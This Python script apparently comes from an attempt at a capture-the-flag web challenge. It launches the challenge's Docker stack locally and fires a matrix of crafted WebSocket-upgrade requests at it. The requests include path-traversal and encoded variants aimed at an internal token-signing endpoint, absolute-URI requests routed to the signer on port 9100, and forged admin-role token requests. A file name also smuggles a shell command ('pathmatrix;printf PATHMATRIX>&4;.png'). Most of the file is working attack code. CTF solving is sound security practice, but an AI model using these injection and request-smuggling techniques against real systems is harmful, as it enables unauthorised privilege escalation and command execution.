#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import base64
import hashlib
import json
import os
import shutil
import socket
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "web_upgrade_path_matrix_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-upgrade-path-matrix"
PORT = 18132
PROCESS_NAME = "pathmatrix;printf PATHMATRIX>&4;.png"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path) -> None:
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def copy_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(seed / rel, RUNTIME / rel)

    seeded = RUNTIME / "uploads" / "whale" / PROCESS_NAME
    seeded.mkdir(parents=True, exist_ok=True)
    (seeded / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def start_stack():
    run(["docker", "rm", "-f", NAME])
    script = """
set -euo pipefail
cp /work/solve/attempt-codex-03/whws_inner/whws_inner.elf /tmp/whws_inner
chmod 755 /tmp/whws_inner
export UPLOAD_DIR=/app/uploads
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
export WS_SOCKET_PATH=/run/whcms/whws.sock
rm -f "$WS_SOCKET_PATH"
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-08/web_upgrade_path_matrix_probe/signer.stdout 2> /work/solve/attempt-codex-08/web_upgrade_path_matrix_probe/signer.stderr &
gosu whcms /tmp/whws_inner > /work/solve/attempt-codex-08/web_upgrade_path_matrix_probe/whws.stdout 2> /work/solve/attempt-codex-08/web_upgrade_path_matrix_probe/whws.stderr &
gosu whcms /app/bin/whcms-web > /work/solve/attempt-codex-08/web_upgrade_path_matrix_probe/web.stdout 2> /work/solve/attempt-codex-08/web_upgrade_path_matrix_probe/web.stderr &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{PORT}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
    )
    for _ in range(120):
        try:
            with socket.create_connection(("127.0.0.1", PORT), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("web stack did not become ready")


def ws_key(label: str) -> str:
    return base64.b64encode(hashlib.sha1(label.encode()).digest()[:16]).decode()


def frame_text(msg: str, mask: bytes = b"C8pm") -> bytes:
    data = msg.encode()
    if len(data) < 126:
        hdr = bytes([0x81, 0x80 | len(data)])
    elif len(data) < 65536:
        hdr = bytes([0x81, 0x80 | 126]) + len(data).to_bytes(2, "big")
    else:
        hdr = bytes([0x81, 0x80 | 127]) + len(data).to_bytes(8, "big")
    enc = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
    return hdr + mask + enc


def recv_until_idle(sock: socket.socket, idle_deadline: float = 0.4, total_deadline: float = 2.0) -> bytes:
    chunks: list[bytes] = []
    end = time.time() + total_deadline
    idle = time.time() + idle_deadline
    while time.time() < end and time.time() < idle:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            continue
        if not chunk:
            break
        chunks.append(chunk)
        idle = time.time() + idle_deadline
        if sum(len(c) for c in chunks) > 65536:
            break
    return b"".join(chunks)


def split_http(raw: bytes) -> tuple[bytes, bytes]:
    marker = raw.find(b"\r\n\r\n")
    if marker < 0:
        return raw, b""
    return raw[: marker + 4], raw[marker + 4 :]


def decode_ws_frames(buf: bytes):
    out = []
    i = 0
    while i + 2 <= len(buf):
        b1, b2 = buf[i], buf[i + 1]
        i += 2
        masked = bool(b2 & 0x80)
        n = b2 & 0x7F
        if n == 126:
            if i + 2 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 2], "big")
            i += 2
        elif n == 127:
            if i + 8 > len(buf):
                break
            n = int.from_bytes(buf[i : i + 8], "big")
            i += 8
        mask = b""
        if masked:
            if i + 4 > len(buf):
                break
            mask = buf[i : i + 4]
            i += 4
        if i + n > len(buf):
            break
        payload = buf[i : i + n]
        i += n
        if mask:
            payload = bytes(b ^ mask[j % 4] for j, b in enumerate(payload))
        out.append({"opcode": b1 & 0x0F, "payload": payload.decode("utf-8", "replace")})
    return out


def build_request(method: str, target: str, headers: list[tuple[str, str]], body: bytes = b"") -> bytes:
    lines = [f"{method} {target} HTTP/1.1", *[f"{k}: {v}" for k, v in headers], "", ""]
    return "\r\n".join(lines).encode() + body


def ws_headers(label: str, host: str = "x") -> list[tuple[str, str]]:
    return [
        ("Host", host),
        ("Upgrade", "websocket"),
        ("Connection", "Upgrade"),
        ("Sec-WebSocket-Key", ws_key(label)),
        ("Sec-WebSocket-Version", "13"),
    ]


def try_case(label: str, request: bytes):
    row = {"label": label, "request_prefix": request[:500].decode("utf-8", "replace")}
    try:
        with socket.create_connection(("127.0.0.1", PORT), timeout=3) as s:
            s.settimeout(0.2)
            s.sendall(request)
            raw = recv_until_idle(s)
            head, rest = split_http(raw)
            status = head.split(b"\r\n", 1)[0].decode("utf-8", "replace") if head else ""
            accepted = " 101 " in f" {status} "
            extra = b""
            if accepted:
                for msg in [
                    json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
                    json.dumps({"type": "auth", "token": ""}, separators=(",", ":")),
                    json.dumps({"type": "process", "name": PROCESS_NAME}, separators=(",", ":")),
                ]:
                    s.sendall(frame_text(msg))
                    extra += recv_until_idle(s, idle_deadline=0.25, total_deadline=1.0)
            frames = decode_ws_frames(rest + extra)
            payload_text = "\n".join(f["payload"] for f in frames)
            row.update(
                {
                    "status": status,
                    "accepted_101": accepted,
                    "http_prefix": head[:1200].decode("utf-8", "replace"),
                    "body_or_ws_hex_prefix": (rest + extra)[:300].hex(),
                    "body_or_ws_text_prefix": (rest + extra)[:1200].decode("utf-8", "replace"),
                    "frames": frames,
                    "process_ok": '"process","ok":true' in payload_text or "PATHMATRIX" in payload_text,
                    "signer_like": any(x in (head + rest + extra).decode("utf-8", "replace").lower() for x in ["invalid secret", '"token"', "forbidden"]),
                }
            )
    except Exception as exc:
        row["error"] = repr(exc)
    return row


def main() -> None:
    copy_runtime()
    proc = None
    secret = (RUNTIME / "run" / "signer_secret").read_text().strip()
    body = b'{"username":"whale","role":"admin"}'
    json_headers = [
        ("Content-Type", "application/json"),
        ("Content-Length", str(len(body))),
    ]
    targets = [
        ("/ws", "normal_ws"),
        ("/ws/", "ws_slash"),
        ("/ws?x=/sign-token", "ws_query_sign_token"),
        ("/sign-token", "sign_token_path"),
        ("/public-key", "public_key_path"),
        ("/assets/realtime.js", "asset_realtime_path"),
        ("/dashboard", "dashboard_path"),
        ("/post/1", "post_path"),
        ("/upload", "upload_path"),
        ("/WS", "uppercase_ws"),
        ("/%77s", "percent_ws"),
        ("/ws/../sign-token", "dotdot_sign_token"),
        ("/ws%2f..%2fsign-token", "encoded_dotdot_sign_token"),
        (f"http://127.0.0.1:{PORT}/ws", "absolute_self_ws"),
        ("http://127.0.0.1:9100/sign-token", "absolute_signer_sign_token"),
        ("//127.0.0.1:9100/sign-token", "scheme_relative_signer"),
    ]
    cases = []
    for target, label in targets:
        cases.append((f"GET_upgrade_{label}", build_request("GET", target, ws_headers(label))))
    cases.extend(
        [
            (
                "GET_upgrade_host_signer_sign_token",
                build_request("GET", "/sign-token", ws_headers("host_signer", "127.0.0.1:9100")),
            ),
            (
                "POST_upgrade_sign_token_no_secret",
                build_request("POST", "/sign-token", ws_headers("post_no_secret") + json_headers, body),
            ),
            (
                "POST_upgrade_sign_token_with_secret_control",
                build_request(
                    "POST",
                    "/sign-token",
                    ws_headers("post_secret") + [("x-whcms-internal", secret)] + json_headers,
                    body,
                ),
            ),
            (
                "POST_upgrade_absolute_signer_with_secret_control",
                build_request(
                    "POST",
                    "http://127.0.0.1:9100/sign-token",
                    ws_headers("post_abs_secret") + [("x-whcms-internal", secret)] + json_headers,
                    body,
                ),
            ),
        ]
    )
    try:
        proc = start_stack()
        rows = [try_case(label, req) for label, req in cases]
        summary = {
            "case_count": len(rows),
            "accepted": [r["label"] for r in rows if r.get("accepted_101")],
            "signer_like": [r["label"] for r in rows if r.get("signer_like")],
            "process_ok": [r["label"] for r in rows if r.get("process_ok")],
            "statuses": {r["label"]: r.get("status", "") for r in rows},
        }
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        (OUT / "rows.jsonl").write_text("\n".join(json.dumps(r) for r in rows) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()


if __name__ == "__main__":
    main()
